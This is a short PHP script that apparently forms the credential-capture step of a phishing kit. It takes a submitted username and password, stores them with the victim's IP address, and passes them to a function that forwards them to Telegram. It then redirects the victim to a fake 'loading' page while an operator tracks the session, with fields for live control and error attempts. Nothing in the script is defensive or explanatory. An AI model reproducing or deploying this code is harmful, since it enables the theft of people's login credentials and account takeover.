<?php
session_start();
require_once __DIR__ . '/config.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: index.php');
    exit;
}

$sid = limpiarId((string)($_POST['sid'] ?? ($_SESSION['user_sid'] ?? '')));
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(bin2hex(random_bytes(3)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$usuario = trim((string)($_POST['usuario'] ?? ''));
$clave = trim((string)($_POST['clave'] ?? ''));

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

$sesiones[$sid]['campo1'] = $usuario;
$sesiones[$sid]['campo2'] = $clave;
$sesiones[$sid]['estado'] = 'cargando';
$sesiones[$sid]['destino'] = 'carga';
$sesiones[$sid]['error'] = false;
$sesiones[$sid]['desconectado_forzado'] = false;
$sesiones[$sid]['ultimo_latido'] = time();
$sesiones[$sid]['ultima_conexion_telegram'] = true;
$sesiones[$sid]['ip'] = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
if (!isset($sesiones[$sid]['intentos_pass_err'])) {
    $sesiones[$sid]['intentos_pass_err'] = 0;
}

reenviarTarjetaTelegram($sid, $sesiones[$sid]);
guardarSesiones($sesiones);

header('Location: carga.php?sid=' . urlencode($sid));
exit;
